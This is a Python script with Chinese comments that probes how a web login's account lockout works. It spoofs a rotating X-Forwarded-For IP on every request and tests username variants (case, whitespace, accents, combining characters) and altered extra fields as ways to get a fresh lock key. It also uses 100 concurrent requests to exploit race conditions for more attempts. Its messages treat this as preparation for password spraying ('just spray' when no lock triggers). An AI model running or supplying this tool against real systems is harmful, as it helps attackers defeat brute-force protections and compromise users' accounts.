#!/usr/bin/env python3
"""lock_scope_probe.py — 60 发以内摸清一个登录锁的全部维度。

只做“定锁”测量，不做爆破。所有探针都用随机一次性用户名，不污染真实账号。

用法:
  python3 lock_scope_probe.py \
    --url https://host/admin/auth/login \
    --user-field username --pass-field password \
    --extra '{"loginType":"1"}' \
    --lock-words '锁定,稍后再试,频繁,too many,locked' \
    --ok-codes 200,4001,0

输出：阈值、冷却文案、每个维度是否为锁键成分、并发竞态增益。
"""
import argparse, json, random, string, sys, time
import urllib3, requests
from concurrent.futures import ThreadPoolExecutor

urllib3.disable_warnings()

ACC = {'a': 'áàäâãåāăą', 'e': 'éèëêēėę', 'i': 'íìïîīį', 'o': 'óòöôõō',
       'u': 'úùüûū', 'n': 'ñńň', 'c': 'çćč', 's': 'śš', 'z': 'źż', 'y': 'ýÿ'}


def rnd(n=8):
    return 'q' + ''.join(random.choice(string.ascii_lowercase) for _ in range(n))


def rnd_ip():
    return '.'.join(str(random.randint(1, 254)) for _ in range(4))


class Probe:
    def __init__(self, a):
        self.a = a
        self.ok = set(a.ok_codes)
        self.lock_words = [w.strip() for w in a.lock_words.split(',') if w.strip()]
        self.hits = 0

    def post(self, user, pw='__probe__', extra=None):
        body = {self.a.user_field: user, self.a.pass_field: pw}
        body.update(json.loads(self.a.extra) if self.a.extra else {})
        if extra:
            body.update(extra)
        h = {'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0',
             'Content-Type': 'application/json', 'X-Forwarded-For': rnd_ip()}
        t0 = time.time()
        try:
            r = requests.post(self.a.url, json=body, headers=h,
                              timeout=self.a.timeout, verify=False)
            txt = r.text or ''
        except Exception as e:
            return {'code': None, 'msg': 'ERR:%s' % e, 'raw': '', 'dt': 0}
        dt = (time.time() - t0) * 1000
        try:
            j = r.json()
            code = str(j.get(self.a.code_field, j.get('code', '?')))
            msg = str(j.get('message') or j.get('msg') or '')
        except Exception:
            code, msg = 'HTTP%d' % r.status_code, txt[:120]
        if self.a.ok_codes and code in self.ok:
            self.hits += 1
            print('!! HIT user=%r code=%s msg=%s' % (user, code, msg))
        return {'code': code, 'msg': msg, 'raw': txt[:200], 'dt': dt}

    def locked(self, r):
        blob = (r['msg'] + ' ' + r['raw']).lower()
        return any(w.lower() in blob for w in self.lock_words)

    def lock_one(self, user, maxn=15):
        """打到一个用户名被锁，返回打到第几发才锁。"""
        for i in range(1, maxn + 1):
            r = self.post(user, 'wrong%d' % i)
            if self.locked(r):
                return i, r
            time.sleep(self.a.delay)
        return None, r


def main():
    p = argparse.ArgumentParser()
    p.add_argument('--url', required=True)
    p.add_argument('--user-field', default='username')
    p.add_argument('--pass-field', default='password')
    p.add_argument('--code-field', default='code')
    p.add_argument('--extra', default='')
    p.add_argument('--ok-codes', default='')
    p.add_argument('--lock-words', default='锁定,稍后再试,频繁,too many,locked,limit')
    p.add_argument('--delay', type=float, default=0.15)
    p.add_argument('--timeout', type=int, default=15)
    p.add_argument('--concurrency', type=int, default=100)
    a = p.parse_args()
    P = Probe(a)
    print('== target:', a.url)

    # 1) 阈值 + 冷却文案
    u0 = rnd()
    n, r = P.lock_one(u0)
    if not n:
        print('[1] 打完 15 发未触发锁定 → 这个面可能不锁，直接喷'); 
        return
    print('[1] 阈值=%d 发  冷却文案=%r' % (n, r['msg'][:80]))

    # 2) 锁键是否含客户端 IP（XFF 已每发轮换，这里换成固定重新探测）
    r2 = P.post(u0, 'x1')
    print('[2] 锁定名重放 → %s  %s' % ('仍锁' if P.locked(r2) else '解锁', r2['code']))

    # 3) 大小写 / 空白 是否与基名共键
    u1 = rnd(); P.lock_one(u1)
    same = []
    for v in [u1.upper(), u1 + ' ', ' ' + u1, u1 + '\t']:
        rr = P.post(v, 'x')
        same.append(P.locked(rr))
    print('[3] 大小写/空白变体仍锁 = %s  ⇒ %s'
          % (same, '键做了 trim+casefold，变体无效' if any(same) else '键=原始字符串，变体可换键'))

    # 4) 重音变体（仅证明“可换键”，不证明折叠）
    u2 = rnd(); P.lock_one(u2)
    acc = ''.join(ACC.get(c, c)[0] if c in ACC else c for c in u2)
    r4 = P.post(acc, 'x')
    print('[4] 重音变体 %r → %s ⇒ %s'
          % (acc, '仍锁' if P.locked(r4) else '新键',
             '不可用' if P.locked(r4) else '可换键（折叠未证，须跑时序闸）'))

    # 5) 组合符变体（unicode_ci / 0900_ai_ci 才折叠）
    u3 = rnd(); P.lock_one(u3)
    r5 = P.post(u3 + '\u0301', 'x')
    print('[5] +U+0301 → %s ⇒ %s'
          % ('仍锁' if P.locked(r5) else '新键',
             '不可用' if P.locked(r5) else '可无限造键（折叠未证）'))

    # 6) extra 字段是否进锁键（loginType / deviceId / tenant）
    if a.extra:
        u4 = rnd(); P.lock_one(u4)
        alt = {k: str(v) + 'x' for k, v in json.loads(a.extra).items()}
        r6 = P.post(u4, 'x', extra=alt)
        print('[6] extra 变体 → %s ⇒ %s' % ('仍锁' if P.locked(r6) else '新键',
              '不在锁键里' if P.locked(r6) else '换了额度（意外收获）'))

    # 7) 并发竞态增益
    u5 = rnd()
    def one(i):
        return P.post(u5, 'race%d' % i)['code']
    with ThreadPoolExecutor(max_workers=a.concurrency) as ex:
        codes = list(ex.map(one, range(a.concurrency)))
    from collections import Counter
    cnt = Counter(codes)
    real = sum(v for k, v in cnt.items() if k not in ('429', '430'))
    print('[7] 并发 %d → %s  非限流响应=%d ⇒ 额度 %dx'
          % (a.concurrency, dict(cnt), real, max(1, real // max(1, n))))
    print('== hits=%d' % P.hits)


if __name__ == '__main__':
    main()
